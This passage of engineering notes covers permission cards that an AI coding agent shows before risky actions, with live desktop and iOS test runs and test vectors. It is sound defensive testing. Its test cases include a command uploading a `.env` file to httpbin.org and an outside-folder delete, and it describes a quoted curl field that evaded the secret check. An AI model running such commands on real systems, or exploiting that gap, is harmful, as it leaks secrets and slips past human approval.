through `ClaudePolicy`), the staged ssh test now reads the card off Pi's real RPC title. Rust:
`crates/proto/tests/permission_card_vectors.rs`, `pi::tests::a_permission_prompts_card_rides_its_mark_line`,
`claude::tests::a_policy_asks_permission_card_decodes_and_a_bad_one_costs_only_itself`, the
coordinator's unit test, and `subagents::child_bridge` (the card arrives on the question mirrored
into the root's doc). Replay before/after (65e29160 vs this step): 204 cases and probes, outcomes,
audit decisions, questions and options identical; every one of the 46 dialogs carries a card. Stub
evals (mutations-heldout + adversarial + adversarial-fresh, recorded and approve; regression-heldout):
2383 + 2383 + 135 rows, zero outcome changes.

Gates: `scripts/check.sh runtime` (npm test 636/0, bot-tools 7/0); the staged
`cypher-permissions.staged.test.mjs` 17/17 against the step-5 package with this step's
`policy/`, `extensions/`, `tools/`, `claude-driver/`, `features/` laid over it; `cargo fmt --check`
and workspace `clippy --all-targets -D warnings` clean; cypher-proto 134 + 15 (vector files),
cypher-harness 113 + 19 + 6 + 66 + 1, cypher-engine lib 487 (2 ignored) and `it` 384 (2 ignored;
no sandbox-only failures this run); `cargo check -p cypher-ui --all-targets` clean.

### 8.4 Step 3 part A notes: desktop (2026-11-29)

Built (commit only): merge `948ac5fe` of `cypher/runtime-refactor` @ `a0ac1522` (polish +
segments; conflicts only in `pi-runtime/package.json`'s test list and `protocol/README.md`'s
vector table, both sides kept), desktop `e8784048`, mock harness `a5f7a449`.

- **One render model**: `permission_card::card_view(card)` (`card_view_in(card, lang)` for
  tests) → `CardView { tone, risk, title, why, relation, fold, details, change }`, `text[lang]`
  else `text.en`, tone `Warning` iff `card.floor` is set. Nothing is worded on the client.
- **Drawing**: `crates/ui/src/composer/permission_draw.rs` draws the sections for both
  surfaces at their own sizes (`COMPOSER_SIZES`, `NEEDS_SIZES`): risk "● label" small and muted
  (the floor's `warning_muted` tone), title semibold, why and relation in body text with labels
  muted, code segments in the code face on inline code's neutral ink and wash (as in the
  transcript; not the emerald chip wash), then the fold row (chevron + `fold`)
  and, open, the details in the code face with marked spans washed (tooltip: the mark's kind)
  and `change` in today's Change block. The composer card's header shield takes the same tone
  (replacing the `serious` guess when a card is present); its text selects and copies as before.
  The Needs you card titles the item with the card's title (`asking_headline`) and caps each
  block at `BLOCK_LINES` lines ("N more lines in the session"), as today's Input block.
- **Fold state**: per request and page on the composer (`Composer.permission_fold`), per request
  id on the Needs you page (`board.permission_folds`); a new request starts folded.
- **Fallback**: no card, or a card that doesn't decode → `permission_card::parse` and today's
  rows/sentences/block, unchanged.
- **Buttons**: untouched code (`permission_actions`, `option_roles`, `shortcut_keys`, the Needs
  you folding).
- **Mock harness**: the ssh escalate demos carry an `outside-sandbox` card; the new marker
  `[mock:permission-card:vectors]` asks every vector row in turn (its own call; the fallback
  row without a card).

Tests: `the_card_view_draws_every_vector_row_in_both_languages` (9 card rows × en/zh, flattened
sections and tone equal `lines`), `a_card_without_chinese_shows_english`,
`the_fallback_row_reads_through_todays_parse`, `a_card_that_does_not_decode_falls_back_to_the_parse`,
`permission_draw::a_long_body_keeps_its_first_lines`, the Needs you windowed test's step 8
(row 1: sections shown, fold opens and shuts, headline = the title; the fallback row: no card,
today's headline), harness `the_live_card_carries_the_policys_card_beside_todays_question` and
`the_vector_demo_asks_every_row_each_its_own_call`. Existing button tests unchanged.

Not done: the composer card has no windowed test (none existed for it); the mark tooltips are
English chrome like the rest of the desktop UI.

Seen on screen (dev instance `permcard-a`, mock harness, light and dark; shots in
`~/.cypher-development/runtime-permcard/shots/desktop-mock-*.png`): the composer card for rows 1–3
(floor tone on row 1, neutral on 2–3, the fold open with marked paths) and the Needs you cards
for rows 1, 5 and 7 through a copy of `scripts/demo/seed-workspace.py` whose permission asks are
the vectors' rows. In Needs you the card's title sits in the card's header, so it reads above the
risk line (the composer reads risk, then title). Where the kept pattern is the whole command (row
1), the fold's title and body show the same command twice.

Gates: `cargo fmt --all --check` clean; workspace `clippy --all-targets -D warnings` clean;
cypher-ui 1329 (1 ignored); cypher-engine lib 505 (2 ignored) and `it` 407 (3 ignored; no
sandbox-only failures); cypher-harness 115 + 19 + 6 + 68 + 1; cypher-proto 140 + vector files.

### 8.5 Step 3 part D notes: live on the desktop and the iOS simulator (2026-11-29)

Setup: private instance `permcard-live` in dev mode (`~/.cypher-development/dev-{engine,ui}-permcard-live`,
built from `ec38d10a` with `development,dev-capture`), local Edge (`wrangler dev` on 27640) so
the phone reaches it, real Pi harness. Runtime: part C's relabelled 1.5.2.7 (minimum 0.4.10)
served on 127.0.0.1:27731 through `CYPHER_PI_RUNTIME_BASE_URL` and installed by `InstallPi`
(installed `policy/card.ts` byte-identical to this branch's). Permission control on, every
approval kind set to Ask, network filtered. Claude Haiku 5.5 at Low on the owner's subscription
(native runtime). Phone: the CypherDev bundle on the iPhone 17 simulator `2D944534`, driven by
`ScreenshotRigUITests`. A scratch project with a dummy `.env` and a dummy folder outside it.
Shots: `~/.cypher-development/runtime-permcard/shots/live-*.png`; helpers in `…/runtime-permcard/live/`.

| # | Case | Desktop (light, dark) | iOS (light, dark) |
|---|---|---|---|
| 1 | Secret upload: `curl -F file=@.env https://httpbin.org/post` with escalate; Deny (nothing sent) | Seen: "Data leaves this machine", warning tone, Send … to httpbin.org, floor sentence, agent purpose, owner quote + "It doesn't ask for this upload", fold "Allow for this task would allow `curl …` until your next message"; buttons Deny / Deny and stop / Allow for this task (`live-1-secret-desktop-composer-*`) | Seen, same sections, the body scrolls above the unchanged buttons (`live-1-secret-ios-composer-*`) |
| 2 | Outside delete of the dummy folder with escalate; Deny (folder kept) | Seen: "Deletes files outside the project", Delete `~/…/old-cache`, "This step matches it", fold open with the full command (`live-2-delete-desktop-composer-*`, `live-2-delete-desktop-fold-open-*`) | Seen (`live-2-delete-ios-composer-*`) |
| 3 | New domain (filtered network, `curl https://example.org`); Deny | Seen: "Reaches a new site", Reach example.org, fold "Always allow would always allow `example.org`", four buttons as today (`live-3-domain-desktop-composer-*`) | Seen (`live-3-domain-ios-composer-light`, `-dark`; the dark one from a second ask, see below) |
| 4 | Escalate (`mkdir … && date > … && cat …` outside the sandbox); Run once (harmless, ran) | Seen: "Runs outside the sandbox", Run `mkdir -p …` and 2 more commands (Haiku added `&& cat`), the owner's "ask every time" rule, fold "Full command" only (Run once offers no kept pattern) (`live-4-escalate-desktop-composer-*`, `-fold-open-light`) | Seen (`live-4-escalate-ios-composer-*`) |
| 5 | Artifact publish (Claude built-in); Deny (nothing published) | Seen: "Data leaves this machine", Publish `/private/tmp/claude-501/…` on claude.ai, fold "Full input · asks every time", buttons as today incl. Always allow / Allow for this chat (`live-5-artifact-desktop-composer-*`) | Seen (`live-5-artifact-ios-composer-*`) |
| N | Needs you: a workspace routine's outside delete (escalate); denied **from the phone** | Seen: the card in the Needs you page, title in the header (plain text, as §8.4), risk, why, purpose, fold; no owner line (a routine has no owner words) (`live-6-needs-desktop-*`) | Seen: sheet card + its buttons (Stop / Deny / Allow for this task) (`live-6-needs-ios-light`, `-dark`, `-dark-buttons`); Deny tapped, the sheet emptied, the folder stayed (`live-7-needs-ios-after-deny`) |

Every denial held: the upload never ran ("The user denied running this outside the sandbox"),
`old-cache` still holds its two files, nothing was published, example.org was refused (403).

Found and fixed (commit `2ee03183`, tests in `cypher-permissions-card.test.mjs`, `npm test`
643/0): a secret sent as a curl form field read "Send `file=@.env` to httpbin.org" (title, why
and target): `core.ts` `secretFileName` now names the file (`.env`), also through curl's
`;type=`/`;filename=` options. Tested only; the live instance ran the Runtime as packaged.

Seen and left as they are (for the owner):

- **"It doesn't ask for …" is the consent check's word, not a reading of the request.** The
  network re-ask's owner words were "Please try again, exactly: curl … https://example.org …";
  the card said "It doesn't ask for reaching this site" (the first ask, "Check whether
  example.org is reachable …", read "This step matches it"). The secret upload's "run the same
  curl command again with escalate" read "It doesn't ask for this upload". `scanConsents` wants
  an action word and the target; a short follow-up has neither, so `not-mentioned` overstates.
  This is §10's open wording question (没有要求 vs 没有提到) seen live.
- **The network ask ends when curl gives up.** The first domain ask was answered "denied" by
  curl's proxy CONNECT timeout (about 5 min) while the card still showed; the re-ask used
  `--connect-timeout 1200`. Not a card change.
- **The Artifact title shows Claude Code's scratch path** (`/private/tmp/claude-501/-Users-…`,
  capped at 80). The file name would say more; the tool table's `{file_path}` gives the path.
- **A quoted form field** (`-F 'file=@.env;type=text/plain'`) was not seen by the secret floor in
  a test run while writing the fix (the card read "Run `curl …` outside the sandbox", not
  "Send"): risk.ts's flow, not the card; not investigated further. Worth a look, since under
  Assisted a line the floor misses goes to the reviewing model.
- **The read-only escalate `ls -la ~/Library/LaunchAgents` ran without asking**, the policy's
  read-only rule, so case 4 used a write.

## 9. Vectors: `protocol/vectors/permission-card-v1.json`

Each row has `facts` (the input of `permissionCard`), `permission` (`kind`, `toolCallId`,
`card`), `question` and `options` (today's, unchanged), `lines.en` / `lines.zh` (the rendered
sections) and `source`. The source gives the audit file, line and time, plus a note saying what
the audit doesn't record and was supplied. The audit records neither the agent's purpose, nor
the owner's words, nor the judge's concern. Where a row needs them they are supplied, and the
note says so.

| # | Row | Source |
| --- | --- | --- |
| 1 | secret upload (floor), owner words don't ask for it, purpose (the mock's Example A words) | dev `local-engine-claude-native` audit line 1, 2026-11-26T18:04:44.701Z |
| 2 | outside delete, one folder, judge's note, owner words don't ask for it | installed audit line 6107, 2026-11-27T04:57:59.787Z |
| 3 | outside delete, two folders the owner's words name (covered), no judge answered | installed audit line 2961, 2026-11-18T02:39:35.937Z (timeout words from line 4603) |
| 4 | permission-file write (floor), Run once only | installed audit line 6399, 2026-11-28T00:30:33.641Z |
| 5 | new domain, owner's "Ask me" setting (floor `owner-rule`) | constructed: no audit on this Mac has a domain ask; host and command from line 831 |
| 6 | plain escalate kept for the project, judge's note, no owner words (lang en) | installed audit line 5913, 2026-11-26T09:03:52.528Z |
| 7 | file tool sensitive read, judge's note in Chinese | installed audit line 2623, 2026-11-17T01:53:28.475Z |
| 8 | Claude built-in: Artifact delete, held every call (lang en, match unknown) | dev `dev-engine-runtime-refactor` audit line 2, 2026-11-28T01:14:19.201Z; link from runtimes.md §15.17 B5 |
| 9 | remote branch delete, owner asked to merge, not to delete | installed audit line 3458, 2026-11-20T11:35:27.650Z |
| 10 | fallback: no card, today's parse | installed audit line 2571, 2026-11-12T01:09:01.265Z |

No secret values appear in the rows. The commands that read secrets reference them by file or
variable name only. Paths and hosts are kept as recorded.

## 10. Open questions for the owner

1. **"没有提到" → "没有要求".** The mock says 「…」，没有提到上传。 The code checks whether the
   words *ask for* the action on the targets, not whether they mention it. Row 2's words are
   「删除要问」: they mention deleting but don't ask for it, and "没有提到删除" would be false.
   The design uses 没有要求{noun}. The other choice would be to keep 没有提到 and accept that
   it is wrong for words like row 2's.
2. **Artifact's Always / This chat.** Both are offered, but the floor holds every Artifact call,
   so neither is ever used (§5.4). The buttons stay as they are, per the brief, and the fold
   says "每次都会问你". Should a later change offer only Allow once there?
3. **Push title.** It could name the category ("需要你批准：内容离开本机") without sending any
   prompt content. The default is no change.

## Facts in the brief that did not hold

- **"The buttons Stop / Deny / Always / This chat / Run once."** That is one option set's iOS
  captions. Today's sets vary by request: "Allow for this task", "Always in <project>" + "Once",
  "Allow once", "Allow for this command" (§6.4). The design keeps all of them unchanged.
- **The mock's fold "Always 会允许 `curl …`" for the secret upload.** That ask offers no
  Always. It offers "Allow for this task", which keeps the pattern until the owner's next message
  (dev audit line 1: `offered` + options). The fold names the real button.
- **"the desktop card parses facts back out of labels like 'Purpose:'/'Command:'/'Pattern:'."**
  True. The iOS panel does the same (`PermissionPanel.swift:86`). The `cypher-permission:` line
  already carries JSON (kind, toolCallId), and both adapters already decode it, so the payload
  needs no new channel.
- **"how language is picked the same way the UI picks it today."** The UI doesn't pick one: no
  locale is read anywhere, and all chrome is English (§5.6). The card takes the owner's
  language from their words instead.
- **"Note each row's audit line … real audit cases for a new domain and a Claude built-in."**
  No audit on this Mac has a domain ask: the installed audit and 11 dev instances' audits have
  no `net:` entry. The Artifact asks exist only in dev instances' audits, recorded as
  `tool:Artifact` with no input. Row 5 is constructed, and row 8 takes its input from the live
  checklist notes.
- **Example A's "`.env` 里有 API_TOKEN 等密钥" and "一个公开粘贴站", Example B's "约 6.1 GB".** The
  policy has none of these facts (§7).
- **Example B's "和这一步一致" for "把磁盘空间腾出来".** The code's consent check needs the words
  to name the targets, so those words would read 没有要求删除. Row 3 shows a covered case with
  words that do name the targets.
